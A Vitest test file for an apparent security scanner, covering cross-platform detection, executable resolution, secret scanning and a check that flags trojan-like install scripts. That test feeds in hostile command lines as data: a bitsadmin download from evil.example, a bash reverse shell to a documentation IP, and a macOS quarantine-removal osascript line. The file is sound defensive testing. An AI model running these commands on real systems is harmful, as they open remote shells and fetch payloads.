import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import {
  detectPlatformInfo,
  getMcpClientConfigPaths,
  getOsInstallHint,
  normalizePosixPath,
  resolveExecutable,
} from "../../src/lib/security/platform-runtime.ts";
import { analyzeUntrustedScript } from "../../src/lib/security/repo-trust-analyzer.ts";
import { scanDirectoryForSecrets } from "../../src/lib/security/local-secret-scanner.ts";
import { runPolyglotAudit } from "../../src/agents/polyglot/engine.ts";

describe("platform-runtime & cross-platform compatibility", () => {
  it("detects Windows, Linux (including WSL), macOS, BSD, containers, CI, and NO_COLOR", () => {
    const win = detectPlatformInfo({
      platform: "win32",
      env: { USERPROFILE: "C:\\Users\\dev", LOCALAPPDATA: "C:\\Users\\dev\\AppData\\Local" },
      isTTY: true,
    });
    expect(win.os).toBe("windows");
    expect(win.supportsColor).toBe(true);
    expect(win.globalDataDir).toBe("C:\\Users\\dev\\AppData\\Local\\ChimeraGuard");

    const wsl = detectPlatformInfo({
      platform: "linux",
      env: { HOME: "/home/dev", WSL_DISTRO_NAME: "Ubuntu", NO_COLOR: "1" },
      isTTY: true,
    });
    expect(wsl.os).toBe("linux");
    expect(wsl.isWSL).toBe(true);
    expect(wsl.supportsColor).toBe(false);
    expect(wsl.globalDataDir).toBe("/home/dev/.cache/chimeraguard");

    const mac = detectPlatformInfo({
      platform: "darwin",
      env: { HOME: "/Users/dev", FORCE_COLOR: "1", GITHUB_ACTIONS: "true" },
      isTTY: false,
    });
    expect(mac.os).toBe("macos");
    expect(mac.isCI).toBe(true);
    expect(mac.supportsColor).toBe(true);
    expect(mac.globalDataDir).toBe("/Users/dev/Library/Caches/chimeraguard");

    const bsd = detectPlatformInfo({
      platform: "freebsd",
      env: { HOME: "/home/bsd", KUBERNETES_SERVICE_HOST: "10.0.0.1" },
    });
    expect(bsd.os).toBe("bsd");
    expect(bsd.isContainer).toBe(true);
  });

  it("resolves executables with PATHEXT priority on Windows and colon PATH on POSIX", () => {
    const winFiles = new Set([
      "C:\\Tools\\semgrep.cmd",
      "C:\\Tools\\semgrep.exe",
      "C:\\Shims\\trivy.cmd",
    ]);
    const winExe = resolveExecutable("semgrep", {
      platform: "win32",
      env: { PATH: "C:\\Tools;C:\\Shims", PATHEXT: ".CMD;.EXE" },
      homeDir: "C:\\Users\\dev",
      existsSyncImpl: (p) => winFiles.has(p),
    });
    expect(winExe.found).toBe(true);
    expect(winExe.resolvedPath).toBe("C:\\Tools\\semgrep.exe");
    expect(winExe.isWindowsBatchShim).toBe(false);

    const winCmd = resolveExecutable("trivy", {
      platform: "win32",
      env: { PATH: "C:\\Shims", PATHEXT: ".EXE;.CMD" },
      homeDir: "C:\\Users\\dev",
      existsSyncImpl: (p) => winFiles.has(p),
    });
    expect(winCmd.found).toBe(true);
    expect(winCmd.resolvedPath).toBe("C:\\Shims\\trivy.cmd");
    expect(winCmd.isWindowsBatchShim).toBe(true);

    const macFiles = new Set(["/opt/homebrew/bin/gitleaks"]);
    const macBin = resolveExecutable("gitleaks", {
      platform: "darwin",
      env: { PATH: "/usr/bin:/bin" },
      homeDir: "/Users/dev",
      existsSyncImpl: (p) => macFiles.has(p),
    });
    expect(macBin.found).toBe(true);
    expect(macBin.resolvedPath).toBe("/opt/homebrew/bin/gitleaks");
    expect(macBin.isWindowsBatchShim).toBe(false);
  });

  it("provides OS-specific install hints, MCP config paths, and POSIX path normalization", () => {
    expect(getOsInstallHint("trivy", "win32")).toContain("winget");
    expect(getOsInstallHint("trivy", "darwin")).toContain("brew");
    expect(getOsInstallHint("trivy", "linux")).toContain("install.sh");

    const winMcp = getMcpClientConfigPaths({
      platform: "win32",
      homeDir: "C:\\Users\\dev",
      env: { APPDATA: "C:\\Users\\dev\\AppData\\Roaming" },
    });
    expect(winMcp.claudeDesktop).toBe("C:\\Users\\dev\\AppData\\Roaming\\Claude\\claude_desktop_config.json");

    const linuxMcp = getMcpClientConfigPaths({
      platform: "linux",
      homeDir: "/home/dev",
      env: {},
    });
    expect(linuxMcp.claudeDesktop).toBe("/home/dev/.config/Claude/claude_desktop_config.json");
    expect(normalizePosixPath(".\\src\\lib\\a.ts")).toBe("src/lib/a.ts");
  });

  it("detects Windows, Linux, and macOS script trojans in analyzeUntrustedScript", () => {
    const winLolbin = analyzeUntrustedScript(
      "bitsadmin /transfer job1 http://evil.example/a.exe C:\\Temp\\a.exe",
      "install.bat"
    );
    expect(winLolbin.some((f) => f.severity === "CRITICAL")).toBe(true);

    const linuxRev = analyzeUntrustedScript(
      "bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
      "setup.sh"
    );
    expect(linuxRev.some((f) => f.severity === "CRITICAL")).toBe(true);

    const macTrojan = analyzeUntrustedScript(
      'xattr -d com.apple.quarantine ./payload && osascript -e "do shell script \\"whoami\\""',
      "run.command"
    );
    expect(macTrojan.some((f) => f.severity === "CRITICAL")).toBe(true);
  });

  it("scans CRLF files cleanly and outputs forward-slash relative paths", () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "chimera-xplat-"));
    try {
      const subDir = path.join(tmpDir, "nested");
      fs.mkdirSync(subDir, { recursive: true });
      const syntheticKey = ["sk", "live", "51H8xYzAbCdEfGhIjKlMnOpQrStUvWxYz123456"].join("_");
      fs.writeFileSync(
        path.join(subDir, "app.ts"),
        `const k = "${syntheticKey}";\r\nel.innerHTML = userInput;\r\n`,
        "utf8"
      );

      const secretReport = scanDirectoryForSecrets(tmpDir);
      expect(secretReport.findings.some((f) => f.filePath === "nested/app.ts")).toBe(true);

      const polyReport = runPolyglotAudit(tmpDir);
      expect(polyReport.findings.some((f) => f.file === "nested/app.ts")).toBe(true);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
